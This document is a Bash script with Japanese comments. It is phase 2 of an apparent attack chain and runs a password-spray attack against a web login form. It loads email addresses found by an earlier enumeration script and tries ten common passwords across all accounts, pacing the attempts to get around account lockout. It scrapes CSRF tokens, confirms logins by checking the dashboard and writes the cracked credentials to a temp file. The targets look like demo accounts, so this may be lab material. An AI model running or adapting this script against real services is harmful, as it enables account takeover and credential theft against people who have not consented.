#!/bin/bash
# フェーズ2: パスワードスプレー攻撃
# 同一アカウントへの連続試行はレート制限（5回失敗でロック）があるため通常のブルートフォースは効かない。
# 1つのパスワードを全アカウントに試してから次のパスワードへ移る「スプレー」で制限を回避する。
# 01_enum_users.sh で列挙したアカウントリストと組み合わせることで未認証から認証突破まで繋がる。

source "$(dirname "$0")/common.sh"

log "=== パスワードスプレー攻撃 ==="

# 01_enum_users.sh の列挙結果を優先して使用
if [ -f /tmp/found_emails.txt ]; then
    mapfile -t EMAILS < <(grep -v '^$' /tmp/found_emails.txt)
    ok "01_enum_users.sh の列挙結果を使用: ${#EMAILS[@]} 件"
elif [ -f /tmp/found_users.txt ]; then
    mapfile -t EMAILS < <(cut -d: -f2 /tmp/found_users.txt | grep -v '^$')
else
    EMAILS=(
        "hanako.tanaka@email.demo.nrkk.technology"
        "jiro.suzuki@email.demo.nrkk.technology"
        "taro.kanrisha@email.demo.nrkk.technology"
        "admin@email.demo.nrkk.technology"
    )
fi

# よく使われるパスワードリスト（NCSC/HaveIBeenPwned Top10相当）
# ユーザーごとに異なる弱いパスワードが設定されているため、
# スプレーを続けるとパスワードごとに異なるアカウントが突破できる
PASSWORDS=(
    "123456"
    "qwerty"
    "welcome"
    "letmein"
    "iloveyou"
    "admin123"
    "monkey"
    "dragon"
    "sunshine"
    "master"
)

FOUND_CREDS=()

# パスワードスプレー: 外側がパスワード、内側がアカウント
# → 同一アカウントへの連続試行を避けてレート制限を回避
for PASS in "${PASSWORDS[@]}"; do
    log "パスワード「${PASS}」を全アカウントにスプレー中..."
    for EMAIL in "${EMAILS[@]}"; do
        # 既に突破済みのアカウントはスキップ
        already=0
        for c in "${FOUND_CREDS[@]}"; do
            [[ "$c" == "${EMAIL}:"* ]] && already=1 && break
        done
        [ "$already" = "1" ] && continue

        CSRF=$(curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL/login" \
            | grep -oP 'name="_token" value="\K[^"]+' | head -1)

        STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
            "$BASE_URL/login" \
            -d "email=${EMAIL}&password=${PASS}&_token=${CSRF}" \
            -L)

        if [ "$STATUS" = "200" ]; then
            BODY=$(curl -s -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL/dashboard")
            if echo "$BODY" | grep -q "ダッシュボード\|dashboard\|logout"; then
                ok "認証成功: $EMAIL / $PASS"
                FOUND_CREDS+=("$EMAIL:$PASS")
                rm -f "$COOKIE_JAR"
            fi
        else
            warn "失敗: $EMAIL / $PASS (HTTP $STATUS)"
        fi
        sleep 0.3
    done
    sleep_delay
done

log "パスワードスプレー完了"
if [ ${#FOUND_CREDS[@]} -gt 0 ]; then
    ok "取得した認証情報:"
    for c in "${FOUND_CREDS[@]}"; do echo "  $c"; done
    printf '%s\n' "${FOUND_CREDS[@]}" > /tmp/found_creds.txt
    ok "認証情報を /tmp/found_creds.txt に保存"
else
    warn "認証情報の取得に失敗"
fi
